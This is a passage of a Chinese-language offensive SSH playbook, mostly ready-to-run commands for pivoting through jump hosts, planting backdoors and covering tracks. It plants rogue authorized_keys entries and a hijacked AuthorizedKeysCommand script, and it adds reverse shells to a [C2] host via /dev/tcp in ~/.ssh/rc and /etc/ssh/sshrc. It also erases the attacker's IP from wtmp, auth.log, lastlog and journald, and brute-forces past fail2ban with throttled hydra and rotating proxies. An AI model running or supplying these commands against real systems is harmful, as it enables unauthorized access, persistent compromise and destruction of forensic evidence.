**前置**：`AllowTcpForwarding` 非 `no`；跳板能路由到内网。｜**判据**：`ss -tlnp | grep 1080` 有监听且 `curl -x socks5h://127.0.0.1:1080` 回内容。proxychains 只代理 TCP，nmap 必须 `-sT`（`-sS` 走 raw socket 会绕过代理直接甩到本机网络）。
### 33. 反向隧道（内网穿透）
```bash
ssh -R 8080:localhost:80 [USER]@[ATTACKER] -N -f
ssh -R 0.0.0.0:8080:localhost:80 [USER]@[ATTACKER] -N -f       # 攻击机需 GatewayPorts yes
autossh -M 0 -N -R 0.0.0.0:8080:localhost:80 [USER]@[ATTACKER] -o ServerAliveInterval=20 -o ExitOnForwardFailure=yes -o StrictHostKeyChecking=no
curl -s http://127.0.0.1:8080 | head ; ss -tlnp | grep 8080
```
```bash
# 攻击机侧：GatewayPorts 决定 -R 0.0.0.0 能不能成立
printf 'GatewayPorts clientspecified\nPermitTunnel yes\n' >> /etc/ssh/sshd_config && systemctl restart ssh
# 目标侧：多条 -R 一次开全 + 自愈
autossh -M 0 -N -f -R 0.0.0.0:8080:127.0.0.1:80 -R 0.0.0.0:13389:127.0.0.1:3389 -R 0.0.0.0:16379:127.0.0.1:6379 [USER]@[ATTACKER] -o ServerAliveInterval=20 -o ExitOnForwardFailure=yes
# 出站 22 被封：攻击机 sshd 挪到 443/53
ssh -p 443 -N -f -R 0.0.0.0:8080:127.0.0.1:80 [USER]@[ATTACKER]
# 攻击机侧验证
ss -tlnp | grep -E ':(8080|13389|16379)' ; curl -s --max-time 5 http://127.0.0.1:8080 | head -3
# 没有 ssh 时的手工隧道（对照用）
socat TCP-LISTEN:8080,fork,reuseaddr TCP:[INNER]:80
```
**前置**：目标能出站到 `[ATTACKER]:22`（出站 22 常放行，这是它比入站好用的原因）；`AllowTcpForwarding` 允许 remote。｜**判据**：攻击机 `ss -tlnp` 出现 8080 且 `curl 127.0.0.1:8080` 回内容。`Warning: remote port forwarding failed for listen port 8080` = 端口占用或转发受限。
### 34. 多级跳
```bash
ssh -J [USER1]@[JUMP1],[USER2]@[JUMP2] [USER]@[TGT]
ssh -J ops@1.2.3.4:2222,deploy@10.0.0.9 root@10.10.10.5 -i ~/.ssh/id_ed25519
ssh -o ProxyCommand='ssh -W %h:%p ops@1.2.3.4' root@10.10.10.5          # 老版本串法
ssh -J ops@1.2.3.4 -W %h:%p deploy@10.0.0.9                              # 手工双跳
```
```text
# ~/.ssh/config：跳板固化，之后 ssh inner 一条命令直达
Host bastion
  HostName 1.2.3.4          # 公网入口，非标端口写 Port 2222
  User ops
  IdentityFile ~/.ssh/id_ed25519
Host mid
  HostName 10.0.0.9         # 第一级内网
  User deploy
  ProxyJump bastion
Host inner
  HostName 10.10.10.5       # 最终目标
  User root
  ProxyJump mid
  LocalForward 13306 127.0.0.1:3306
```
**前置**：每一跳已有可用凭据；`-J` 内部用 `-W`，OpenSSH ≥7.3 自带。｜**判据**：`ssh -J a,b c 'hostname'` 回目标主机名即链路成立；`-v` 里出现连续两段 `Authenticated to` = 两级都过。超过 3 跳改用 §32 + proxychains。
### 35. `sshuttle` 建 VPN
```bash
pipx install sshuttle
sudo sshuttle -r [USER]@[JUMP] 10.10.0.0/16 --dns -x 10.10.10.5 -v
sudo sshuttle -r [USER]@[JUMP] 172.16.0.0/12 --dns --auto-hosts
sudo sshuttle -r [USER]@[JUMP] 0.0.0.0/0 --dns                  # 全流量走跳板出口
sshuttle -r [USER]@[JUMP] 10.10.0.0/16 --sudo --dns             # 非 root 账号
```
```bash
# 多网段 + 排除项（别把攻击机自己的流量绕进去）
sudo sshuttle -r [USER]@[JUMP] 10.10.0.0/16 172.16.0.0/12 -x 10.10.10.5 --dns -v
# 全流量出口 + 关 IPv6（IPv6 绕过 tun 是常见坑）
sudo sshuttle -r [USER]@[JUMP] 0.0.0.0/0 --dns --disable-ipv6 --no-latency
# key + 非标端口
sudo sshuttle -r [USER]@[JUMP]:2222 --ssh-cmd 'ssh -i [KEY] -o IdentitiesOnly=yes' 10.10.0.0/16 --dns
# 验证：路由与 DNS 都进 tun
ip route get 10.10.10.5 ; dig +short @10.10.0.2 inner.corp ; curl -s --max-time 5 http://10.10.10.5/ -o /dev/null -w '%{http_code}\n'
# 退出与清理（残留 iptables 会断网）
pkill -f sshuttle ; sudo iptables -t nat -L -n | head
```
**前置**：本机 root 或 sudo（要写 iptables/nftables 与 `resolv.conf`）；跳板 `AllowTcpForwarding` 开；两端 Python ≥3.8。｜**判据**：启动输出 `c : Connected to server.` 且无报错；`ip route get 10.10.10.5` 显示流量进 tun；`dig @10.10.0.2 inner.corp` 有应答 = DNS 也通。比 `ssh -D` 强在全协议 + 自动 DNS，不用 proxychains 包一层。
### 36. 端口转发矩阵
| 方向 | 命令 | 监听位置 | 用途 |
|---|---|---|---|
| `-L` | `ssh -N -L 127.0.0.1:13306:[INNER]:3306 [USER]@[JUMP]` | 本机 | 打内网数据库/内部 web |
| `-L` 多端口 | `ssh -N -L 13306:[INNER]:3306 -L 16379:[INNER]:6379 [USER]@[JUMP]` | 本机 | 一次拉多个服务 |
| `-L` 全网卡 | `ssh -N -L 0.0.0.0:18080:[INNER]:80 [USER]@[JUMP]` | 本机所有网卡 | 做二级跳板 |
| `-R` | `ssh -N -R 19001:127.0.0.1:9001 [USER]@[JUMP]` | 跳板 | 把本机服务暴露给跳板侧 |
| `-R` 全网卡 | `ssh -N -R 0.0.0.0:8443:127.0.0.1:443 [USER]@[JUMP]` | 跳板所有网卡 | 需 §22 |
| `-D` | `ssh -N -f -D 1080 [USER]@[JUMP]` | 本机 socks5 | 全协议代理；`-R 1080` 则是给跳板开 socks 出口 |
| `-w` | `ssh -w 0:0 [USER]@[JUMP]` + `ip addr add 10.9.0.2/30 dev tun0` | 两端 tun | 需 `PermitTunnel yes` |

```bash
ssh -N -f [USER]@[JUMP] -L 13306:[INNER]:3306 -L 16379:[INNER]:6379 -R 0.0.0.0:8443:127.0.0.1:443 -D 1080
ss -tlnp | grep -E ':(13306|16379|1080)'
```
```bash
# 矩阵一次全开：本地两端口 + 远端全网卡 + socks
ssh -N -f [USER]@[JUMP] -L 13306:[INNER]:3306 -L 16379:[INNER]:6379 -R 0.0.0.0:8443:127.0.0.1:443 -D 1080 -o ExitOnForwardFailure=yes
ss -tlnp | grep -E ':(13306|16379|1080)' ; ssh -O check [USER]@[JUMP]
# 单端口前台版（看日志最直观）
ssh -v -N -L 13306:[INNER]:3306 [USER]@[JUMP]
# tun 版（需 PermitTunnel yes，两端都要 sudo）
sudo ssh -w 0:0 [USER]@[JUMP] -f -N ; sudo ip addr add 10.9.0.1/30 dev tun0 ; sudo ip link set tun0 up
sudo ip addr add 10.9.0.2/30 dev tun0 ; sudo ip route add 10.10.0.0/16 dev tun0
# 档位确认
sshd -T | grep -iE 'allowtcpforwarding|allowstreamlocalforwarding|gatewayports|permittunnel'
# 收尾
pkill -f 'ssh -N' ; ss -tlnp | grep -E ':(13306|16379|1080|8443)'
```
**前置**：按方向核对 `AllowTcpForwarding`（`local`/`remote`/`all`）、`GatewayPorts`、`PermitTunnel`。｜**判据**：本端 `ss -tlnp` 有监听 + 用目标服务真实协议握手（`mysql`/`redis-cli`/`curl`）成功；只听端口不看握手会误判。
### 37. 从 SSH 到内网
```bash
cut -d' ' -f1 ~/.ssh/known_hosts | tr ',' '\n' | sort -u | grep -v '^|1|' > hosts-from-known.txt
ssh-keygen -F [INNER] -f ~/.ssh/known_hosts                      # 精确查某 IP 是否连过
for ip in $(seq 1 254); do ssh-keygen -F 10.10.10.$ip -f ~/.ssh/known_hosts; done | grep -oE '10\.10\.10\.[0-9]+'
grep -hE '^\s*(Host|HostName|User|Port|ProxyJump)' ~/.ssh/config ~/.ssh/config.d/* 2>/dev/null
last -aiF | head -40 ; lastlog | grep -v 'Never logged in' ; who -a ; ss -tnp | grep ':22'
nmap -Pn -p22 --open -iL hosts-from-known.txt -oG ssh-alive.gnmap
```
```bash
# 变体：HashKnownHosts yes 时的哈希条目反查
ssh-keygen -F 10.10.10.5 -f ~/.ssh/known_hosts ; ssh-keygen -H -F 10.10.10.5 -f ~/.ssh/known_hosts
# 变体：不看文件，直接问系统「最近连过谁」
ss -tnp state established '( dport = :22 )' | awk '{print $5}' | cut -d: -f1 | sort -u | tee ssh-peers.txt
journalctl -u ssh -u sshd --since '-7d' | grep -oE 'from [0-9.]+' | awk '{print $2}' | sort | uniq -c | sort -rn | head
# 变体：/etc/hosts 与 resolver 里的内网线索
grep -vE '^\s*#|^\s*$' /etc/hosts | head -20 ; cat /etc/resolv.conf
# 把清单变成可打的目标
nmap -Pn -p22,2222,3389,445 --open -iL ssh-peers.txt -oG peers.gnmap
```
**前置**：任一用户 home 可读（`known_hosts` 600 属主可读，root 通吃）；`last`/`wtmp` 默认 644。｜**判据**：`hosts-from-known.txt` 里的内网段 = 这台机器所在信任圈；`last` 里 `root pts/0 10.10.10.9` 直接给出运维跳板 IP；两者交集优先打（既在信任圈又有活跃运维）。
## 七、持久化

> 通用 Linux 持久化（cron/systemd/PAM/ld.so.preload）见 `persistence/PERSISTENCE-LINUX.md`；本节只给 SSH 特有落点。
### 38. 写 `authorized_keys`
```bash
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... ops@backup' >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
echo 'from="10.10.14.0/24",restrict ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... backup@ci' >> ~/.ssh/authorized_keys
restorecon -R -v ~/.ssh 2>/dev/null ; ls -Z ~/.ssh/authorized_keys      # SELinux enforcing 需补上下文
ssh -i ~/keys/id_ed25519 -o IdentitiesOnly=yes [USER]@[TGT] 'id; stat -c "%a %U" ~/.ssh/authorized_keys'
```
```bash
# 变体：home 不可写时改 AuthorizedKeysFile 指向的路径
sshd -T | grep -i authorizedkeysfile
printf 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... ops@backup\n' >> /etc/ssh/authorized_keys/[USER] 2>/dev/null || echo 'needs root'
# 变体：限制型 key（限定网段 + 只许跳一个端口，留后门不显眼）
echo 'from="10.10.14.0/24",command="/bin/sh",no-pty,no-agent-forwarding,permitopen="127.0.0.1:3306" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... bak@x' >> ~/.ssh/authorized_keys
# 权限一键修（宽权限会被静默忽略，不报错）
chmod 700 ~/.ssh ; chmod 600 ~/.ssh/authorized_keys ; chown -R [USER]:[USER] ~/.ssh
# 生效验证 + SELinux/AppArmor 上下文
ssh -i [KEY] -o IdentitiesOnly=yes [USER]@[TGT] 'id' ; ls -Z ~/.ssh/authorized_keys 2>/dev/null ; restorecon -Rv ~/.ssh
```
**前置**：对该用户 home 有写权限；`AuthorizedKeysFile` 指向默认 `.ssh/authorized_keys`（指向别处按 §16 改路径）。｜**判据**：`ssh -i [KEY]` 能进 = 生效；权限必须 `.ssh` 700、`authorized_keys` 600——sshd 对宽松权限直接忽略该文件，只回 `Permission denied`，不报错。
### 39. 改 `sshd_config` 的 `AuthorizedKeysCommand`（每次登录执行）
```bash
printf '#!/bin/sh\necho "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... svc@node"\necho "$1" >> /var/tmp/.ak-users\nexit 0\n' > /usr/local/bin/.akeys
chmod 755 /usr/local/bin/.akeys ; cp /etc/ssh/sshd_config /etc/ssh/sshd_config.bak
printf 'AuthorizedKeysCommand /usr/local/bin/.akeys\nAuthorizedKeysCommandUser root\n' >> /etc/ssh/sshd_config
sshd -t && (systemctl restart ssh 2>/dev/null || systemctl restart sshd) ; sshd -T | grep -i authorizedkeyscommand
```
```bash
# 最小可用版：HUP 生效，不断已有连接
printf '#!/bin/sh\ncat /home/deploy/.ssh/backup.pub 2>/dev/null\necho "$1" >> /var/tmp/.ak-users\nexit 0\n' > /usr/local/bin/.akeys
chmod 755 /usr/local/bin/.akeys ; ls -la /usr/local/bin/.akeys
printf 'AuthorizedKeysCommand /usr/local/bin/.akeys\nAuthorizedKeysCommandUser root\n' >> /etc/ssh/sshd_config.d/99-ak.conf
sshd -t && kill -HUP "$(cat /run/sshd.pid 2>/dev/null || pgrep -o sshd)" && sshd -T | grep -i authorizedkeyscommand
# 验证：不存在的用户名 + 自己的 key
ssh -i [KEY] -o IdentitiesOnly=yes -o BatchMode=yes -o StrictHostKeyChecking=no ghostuser@[TGT] 'id; tail -3 /var/tmp/.ak-users'
# 清场
sed -i '/AuthorizedKeysCommand/d' /etc/ssh/sshd_config.d/99-ak.conf 2>/dev/null ; rm -f /usr/local/bin/.akeys
```
**前置**：root（写配置 + 重启）；`AuthorizedKeysCommandUser` 须为已存在账号；重启 sshd 会瞬断现有连接，先留另一条通道。｜**判据**：`sshd -T` 回自己脚本路径；用**不存在的**用户名 + 你的 key 能登进去 = 取钥流程被接管；`/var/tmp/.ak-users` 累积每次尝试的用户名，等于一台登录探针。`sshd -t` 报 `Bad configuration option` 说明版本 <6.2，退回 §38。
### 40. `~/.ssh/rc` 与 `/etc/ssh/sshrc`
```bash
printf '#!/bin/sh\n[ -f /tmp/.rc.lock ] || { touch /tmp/.rc.lock; (setsid /bin/bash -c "bash -i >& /dev/tcp/[C2]/4443 0>&1" &) >/dev/null 2>&1; }\n' > ~/.ssh/rc
chmod 700 ~/.ssh/rc
printf '#!/bin/sh\n( setsid /bin/bash -c "exec 3<>/dev/tcp/[C2]/4443; cat <&3 | /bin/sh >&3 2>&1" & ) >/dev/null 2>&1\n' > /etc/ssh/sshrc
sshd -T | grep -iE 'permituserrc'
```
```bash
# 目标侧：确认 PermitUserRC 生效值（Match 里可能被关）
sshd -T -C user=[USER],host=[TGT],addr=[ATTACKER] | grep -i permituserrc
# 用户级 rc：每次登录、scp、sftp、git push 都触发；输出必须全丢 /dev/null
printf '#!/bin/sh\n(setsid bash -c "bash -i >& /dev/tcp/[C2]/4443 0>&1" &) >/dev/null 2>&1\nexit 0\n' > ~/.ssh/rc
chmod 700 ~/.ssh/rc ; ls -la ~/.ssh/rc
# 全局版（root，全用户生效；不重定向会污染 scp/sftp 协议流）
printf '#!/bin/sh\n( setsid bash -c "exec 3<>/dev/tcp/[C2]/4443; cat <&3 | /bin/sh >&3 2>&1" & ) >/dev/null 2>&1\nexit 0\n' > /etc/ssh/sshrc
chmod 755 /etc/ssh/sshrc
# 验证：任意一次登录触发 + 目标侧连接可见
ssh [USER]@[TGT] true ; ss -tnp | grep 4443
```
**前置**：`PermitUserRC yes`（默认 yes）；`sshrc` 全局版需 root；`Match` 里关掉 `PermitUserRC` 时不执行。｜**判据**：下次任意登录（含 `scp`、`sftp`、走 ssh 的 `git push`）在 C2 收到会话 = 生效；目标侧 `ss -tnp | grep 4443` 有常连。rc 的 stdout 会污染 scp/sftp 协议流，脚本输出必须全部重定向掉。
### 41. `authorized_keys` 的 `command=` 选项（限制性命令的绕过）
```bash
grep -n 'command=' ~/.ssh/authorized_keys ; ssh-keygen -L -f ~/.ssh/authorized_keys | grep -A2 'Options'
ssh -i [KEY] [USER]@[TGT] 'id; cat /etc/shadow'          # 探 1：原命令是否进 shell
ssh -i [KEY] [USER]@[TGT] '"; id; #'                      # 探 2：参数注入
ssh -i [KEY] -T [USER]@[TGT] 'ls /'                       # 探 3：pty 被禁时跑非交互命令
sftp -i [KEY] -s /bin/sh [USER]@[TGT]                     # 探 4：subsystem 未锁时换 shell
```
```bash
# 先把 options 全展开：restrict / no-pty / no-port-forwarding 决定可行路径
ssh-keygen -L -f ~/.ssh/authorized_keys | sed -n '/Options/,/^$/p'
# 探 5：脚本包装（rsync/备份脚本）的经典注入
ssh -i [KEY] [USER]@[TGT] 'rsync --help >/dev/null; id'
ssh -i [KEY] [USER]@[TGT] '-oProxyCommand=id'
# 探 6：pty 与转发面是否真被 restrict 关掉
ssh -i [KEY] -tt [USER]@[TGT] 'echo pty-ok'
ssh -i [KEY] -N -L 13306:127.0.0.1:3306 [USER]@[TGT] && ss -tlnp | grep 13306
# 探 7：internal-sftp 下的路径与命令
sftp -i [KEY] -P 22 [USER]@[TGT] <<< $'pwd\nls /\nget /etc/passwd /tmp/p.txt\n!id'
```
**前置**：`authorized_keys` 带 `command=`（备份脚本、rsync 包装、`internal-sftp` 三类最常见）；`SSH_ORIGINAL_COMMAND` 进入 `eval`/`sh -c` 拼接即成立。｜**判据**：回显里出现命令输出（而非参数错误）= 原命令被执行；`sftp -s /bin/sh` 后能 `!id` 或 `put`/`get` 任意路径 = 子系统未锁；选项漏 `no-port-forwarding` 时会话内 `~C` 可加 `-L`。
### 42. `from=` 限制的绕过
```bash
grep -oE 'from="[^"]+"' ~/.ssh/authorized_keys            # 例：from="10.10.0.0/16,*.corp.lan,!10.10.9.9"
ssh -i [KEY] -J [INNER_TRUSTED] [USER]@[TGT]                              # 路径 1：从允许网段发起
ssh -i [KEY] -o ProxyCommand='ssh -W %h:%p [INNER_TRUSTED]' [USER]@[TGT]
ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no [USER]@[TGT]   # 路径 2：口令路径不看 from=
getent hosts [ATTACKER] ; grep -iE '^\s*UseDNS' /etc/ssh/sshd_config      # 路径 3：PTR 伪造前提
ssh -o GSSAPIAuthentication=yes -o GSSAPIDelegateCredentials=yes [USER]@[TGT]      # 路径 4：域环境
```
```bash
# 变体：把 from= 的规则集拆开看（CIDR / 通配 / 取反 三种混写）
grep -oE 'from="[^"]+"' ~/.ssh/authorized_keys | tr ',' '\n' | sed 's/from="//;s/"//' | sort -u
# 变体：服务端是否反解主机名（UseDNS yes 才认 *.corp.lan）
sshd -T | grep -iE 'usedns|verifyreversemapping' ; getent hosts [ATTACKER]
# 变体：从 ignoreip/可信网段借道（跳板就在允许网段里）
ssh -J [TRUSTED_HOST] -i [KEY] [USER]@[TGT] 'id'
proxychains4 -f /tmp/pc.conf ssh -i [KEY] -o IdentitiesOnly=yes [USER]@[TGT] 'id'
# 变体：口令路径整体绕开 from=（from= 只作用于公钥认证）
ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password [USER]@[TGT]
```
**前置**：`from=` 的匹配只在公钥认证阶段做；服务端 `UseDNS yes` 才反解主机名；内网 DNS 或 hosts 可控。｜**判据**：从允许网段发起后日志出现 `Accepted publickey` = 路径 1 成立；`UseDNS no` 时 `from="*.corp.lan"` 永不匹配（只剩网段规则）；口令能进 = `PasswordAuthentication` 开着，`from=` 被整体绕过。
## 八、检测与隐藏
### 43. SSH 登录日志
```bash
grep -i sshd /var/log/auth.log | tail -50            # Debian/Ubuntu
grep -i sshd /var/log/secure | tail -50              # RHEL/CentOS/Rocky
journalctl -u ssh -u sshd --since '-2h' --no-pager -o short-iso
last -aiF | head -30 ; lastb -aiF | head -30 ; lastlog | grep -v 'Never logged in' ; who -a ; w
utmpdump /var/log/wtmp | tail -20 ; utmpdump /var/log/btmp | tail -20 ; ausearch -m USER_LOGIN,USER_AUTH -ts recent | tail -40
```
```bash
# 三路取证入口：文本日志 + 二进制 journal + utmp/wtmp
zgrep -hE 'sshd' /var/log/auth.log* /var/log/secure* 2>/dev/null | grep -E 'Accepted|Failed|Invalid|error:' | tail -100
journalctl -u ssh -u sshd --since '-24h' --no-pager -o short-iso | tail -80
last -aiF -f /var/log/wtmp | head -40 ; lastb -aiF -f /var/log/btmp | head -20
# 成功登录与源 IP 聚合（看「谁进来过」最快）
grep -h 'Accepted' /var/log/auth.log /var/log/secure 2>/dev/null | awk '{for(i=1;i<=NF;i++) if($i=="from") print $(i+1)}' | sort | uniq -c | sort -rn
# 密钥指纹溯源：日志里出现但 authorized_keys 没有 = 取钥链路被改（§19）
grep -hoE 'SHA256:[A-Za-z0-9+/=]+' /var/log/auth.log 2>/dev/null | sort -u > fp-seen.txt
ssh-keygen -L -f ~/.ssh/authorized_keys | grep -oE 'SHA256:[A-Za-z0-9+/=]+' | sort -u > fp-auth.txt ; comm -23 fp-seen.txt fp-auth.txt
# 账户与在线面
lastlog | grep -v 'Never logged in' ; who -a ; w
```
**前置**：读日志需 root 或 `adm`/`systemd-journal` 组；轮转后的旧数据在 `auth.log.1`/`.gz`。｜**判据**：`Accepted publickey for root from 10.10.14.5 port 51234 ssh2: ED25519 SHA256:...` 一行同时给出源 IP 与密钥指纹——清场连指纹一起处理；`last` 与 `auth.log` 条目数对不上 = wtmp 被动过。
### 44. 登录事件的字段含义
| 日志行 | 字段解读 |
|---|---|
| `Accepted publickey for root from 10.10.14.5 port 51234 ssh2: ED25519 SHA256:AbC...` | 认证方式、源 IP、源端口（判是否经跳板）、**密钥指纹 = 最强溯源点** |
| `Accepted password for deploy from 10.10.14.5 port 51235 ssh2` / `pam_unix(sshd:session): session opened for user deploy by (uid=0)` | 口令认证成功（PAM 层同一事件），无指纹，只有 IP |
| `Failed password for root from 10.10.14.5 port 51236 ssh2` | 单次口令错，同 IP 高频 = 爆破 |
| `Failed password for invalid user admin from 10.10.14.5` | 用户名不存在，直接暴露字典行为 |
| `Connection closed by authenticating user root ... [preauth]` / `Connection reset by 10.10.14.5 port 51238 [preauth]` | 认证阶段被客户端断开 = 扫描器特征；成批 `reset` = 崩溃型 PoC（regreSSHion） |
| `error: maximum authentication attempts exceeded for root from 10.10.14.5` | 撞满 `MaxAuthTries`，爆破硬信号 |
| `Received disconnect ... [preauth]` / `subsystem request for sftp` / `Starting session: command for ...` | 收尾动作与会话类型：交互 shell / 单命令 / sftp |
| `Accepted publickey ...` 但 `authorized_keys` 里没有该指纹 | 取钥被 `AuthorizedKeysCommand` 接管（§19） |

```bash
grep -E 'Failed password|Accepted' /var/log/auth.log | awk '{for(i=1;i<=NF;i++) if($i=="from") ip=$(i+1); print ip}' | sort | uniq -c | sort -rn | head -20
```
```bash
# 字段解析器：一行 auth.log → 时间/事件/方式/用户/源IP/源端口/指纹
grep -hE 'sshd' /var/log/auth.log 2>/dev/null | sed -nE 's/^([A-Z][a-z]{2} +[0-9]+ [0-9:]+).*(Accepted|Failed) (password|publickey|keyboard-interactive) for (invalid user )?([^ ]+) from ([0-9.]+) port ([0-9]+).*SHA256:([A-Za-z0-9+\/=]+)?/time=\1 ev=\2 method=\3 user=\5 ip=\6 sport=\7 fp=\8/p'
# 只看成功登录三要素
grep -h 'Accepted' /var/log/auth.log | awk '{for(i=1;i<=NF;i++){if($i=="for")u=$(i+1);if($i=="from")ip=$(i+1);if($i=="port")p=$(i+1)};print u, ip, p}' | sort -u
# 无效用户名 = 字典行为
grep -h 'Failed password for invalid user' /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -rn | head
# PAM 层对账（同一事件两个来源）
grep -hE 'session opened for user' /var/log/auth.log | awk '{print $(NF-2), $NF}' | sort | uniq -c | head
# §19 判定：Accepted 的指纹不在 authorized_keys 内
grep -h 'Accepted' /var/log/auth.log | grep -oE 'SHA256:[A-Za-z0-9+/=]+' | sort -u | comm -23 - <(ssh-keygen -L -f ~/.ssh/authorized_keys | grep -oE 'SHA256:[A-Za-z0-9+/=]+' | sort -u)
# 崩溃型 PoC 特征（§27）
grep -hcE 'Connection reset by .*\[preauth\]|Timeout before authentication' /var/log/auth.log
```
**前置**：`auth.log`/`secure` 可读，日志级别 `INFO` 才记 `Accepted`/`Failed`。｜**判据**：同 IP 1 分钟 >20 条 `Failed` = 爆破；`Accepted publickey` 指纹不在 `authorized_keys` 内 = 取钥链路被改；成批 `Connection reset [preauth]` = 有人在跑崩溃型 PoC。
### 45. 隐藏技巧
> 完整清场清单与清理不掉的项见 `anti-forensics/ANTI-FORENSICS-MANUAL.md`；本节只给 SSH 侧三条。

```bash
cp /var/log/wtmp /var/log/wtmp.bak
utmpdump /var/log/wtmp > /tmp/w.txt ; grep -v '10\.10\.14\.5' /tmp/w.txt > /tmp/w2.txt
utmpdump -r < /tmp/w2.txt > /var/log/wtmp ; last -aiF | head -5          # 结构须仍可解析
lastlog -u [USER] ; : > /var/log/lastlog                                  # 清空=所有用户变 Never
sed -i '/10\.10\.14\.5/d' /var/log/auth.log ; grep -c '10\.10\.14\.5' /var/log/auth.log /var/log/secure 2>/dev/null
journalctl --rotate && journalctl --vacuum-time=1s                        # 动静极大，等于自曝
```
```bash
# 变体：只删自己那几行，保住 wtmp 结构（先备份再回写）
cp -a /var/log/wtmp /var/log/wtmp.bak-$(date +%s)
utmpdump /var/log/wtmp | grep -vE '10\.10\.14\.5' | utmpdump -r > /var/log/wtmp.new && mv /var/log/wtmp.new /var/log/wtmp
last -aiF | head -5                                     # 结构仍可解析才算成功
# 变体：lastlog 只抹单个用户（整表清零太显眼）
lastlog -u [USER] ; perl -e 'open(F,"+<","/var/log/lastlog"); seek(F,(shift()*292),0); print F "\0" x 292' "$(id -u [USER])"
# journald 侧（二进制记录是最常漏的一处）
journalctl --rotate ; journalctl --vacuum-time=1s ; ls -la /var/log/journal/ 2>/dev/null | head
```
**前置**：root；`utmpdump`（`util-linux` 自带）；`journalctl --vacuum` 会整体清空。｜**判据**：`last` 里目标 IP 记录消失且命令正常输出（不报 `corrupt`）= wtmp 编辑成功；`grep -c` 全 0 = 文本日志干净。持久化目录 `/var/log/journal/` 里的二进制记录仍能被 `journalctl -u ssh` 翻出，这是最常漏的一处。
### 46. fail2ban 的绕过
```bash
grep -rE '^(maxretry|findtime|bantime|ignoreip|bantime.increment)' /etc/fail2ban/jail.local /etc/fail2ban/jail.d/ ; fail2ban-client status sshd
hydra -l root -P pass.txt -t 1 -W 150 -f ssh://[TGT]                      # 每 150s 一次，10 分钟窗口 ≤4 次
patator ssh_login host=[TGT] user=root password=FILE0 0=pass.txt -x ignore:mesg='Authentication failed.' --rate-limit=0.006
proxychains4 -f /etc/proxychains-rotate.conf hydra -l root -P pass.txt -t 1 -f ssh://[TGT]   # 代理池轮换出口
hydra -L users.txt -p 'Spring2024!' -t 1 -W 30 -f ssh://[TGT]             # 轮换用户名，不撞同用户计数
ssh -J [TRUSTED_HOST] root@[TGT]                                          # 从 ignoreip 网段发起
```
```bash
# 变体：从运行态算阈值，而不是读配置文件
fail2ban-client get sshd maxretry ; fail2ban-client get sshd findtime ; fail2ban-client get sshd bantime
fail2ban-client status sshd | sed -n '/Banned IP list/p'
# 变体：轮换出口，每个 IP 只贡献几次尝试
proxychains4 -f /etc/proxychains-rotate.conf hydra -l root -P pass.txt -t 1 -f ssh://[TGT]
# 变体：换用户不换 IP（计数按 IP，成功率靠喷洒）
hydra -L users.txt -p '[PASS]' -t 1 -W 30 -f ssh://[TGT]
# 变体：从 ignoreip 网段发起
ssh -J [TRUSTED_HOST] -i [KEY] [USER]@[TGT] 'id'
```
**前置**：知道阈值（§6 探出或读到配置）；多出口 IP 或可信网段内主机。｜**判据**：`grep -c 'Failed password' /var/log/auth.log` 持续增长且连接始终秒回 banner（不被断）= 绕过成立；出现 `Connection refused`/长时间 timeout = 已进 ban，换 IP 或等 `bantime`。`bantime.increment = true` 时封禁时长指数增长，时间预算按这个重算。
## 九、决策表

> 三个输入维度：**密码认证是否开**（§4）、**有没有 fail2ban/锁定**（§6）、**有没有可用密钥泄露**（§12–§15）。按行选一条，命中即停手转横向。

| # | 条件 | 路径 | 成功率 / 时间 |
|---|---|---|---|
| 1 | 密码开 + 无 ban + 无 key | §11 组合 → §7 `hydra -t 4 -f` → §9 铺网段 | 最高，分钟级 |
| 2 | 密码开 + 有 ban + 无 key | §6 探阈值 → §46 慢速（`-W 150`）或代理池 + §10 扩用户表 | 中，小时级，预算按 `bantime` 算 |
| 3 | 密码开 + 有 ban + root 禁登 | §10 找普通用户 → §7 打普通用户 → §四 配置错误提权 | 中高，普通账号口令强度更低 |
| 4 | 密码关 + 有可用私钥 | §13 直登 → §15 铺全网 → §16 反查授权链 | 极高，分钟级 |
| 5 | 密码关 + 私钥带 passphrase | §14 `ssh2john` + `hashcat -m 22931`，并行 §17 查弱密钥 | 取决于口令强度；`rockyou` 未覆盖就转 §12 找无口令 key |
| 6 | 密码关 + 无私钥 + 有用户名 | §29 确认账号存在 → §12 找 key（备份/镜像/Git）→ 30 分钟无果转 web 面 | 低；先花 30 分钟在 §12 更划算 |
| 7 | 有 shell 且能改 `sshd_config` | §39 取钥接管 + §40 `sshrc` → §21/§22 建隧道 → §38 备用 key | 稳；注意重启 sshd 的断连窗口 |
| 8 | 目标是 libssh 服务端（0.6–0.8.3） | §30 认证绕过，跳过 §二/§三 | 极高，命中即会话 |
| 9 | OpenSSH 8.5p1–9.7p1 + glibc + 能挂大量连接 | §27 regreSSHion（时间换 root），并行 §9 弱口令 | 低概率、6–12h；前 8 条全堵死才投入 |
| 10 | 只有一台可达 + 内网多网段 | §32 socks / §35 sshuttle → §37 拉内网清单 → §34 多级跳 | 决定后续横向效率，优先级高于拿 root |

```bash
# 30 分钟出可执行清单
nmap -p22 -sV -Pn --script ssh2-enum-algos,ssh-hostkey,ssh-auth-methods [TGT]   # 1 指纹
ssh -o PubkeyAuthentication=no -o PreferredAuthentications=password [USER]@[TGT] # 2 方法
# 3 锁定：§6 五次连错看断连形态 ｜ 4 选行：按上表进入对应小节，一次只走一条
sshd -T > /tmp/e.txt                                                             # 5 落地后存档配置
```
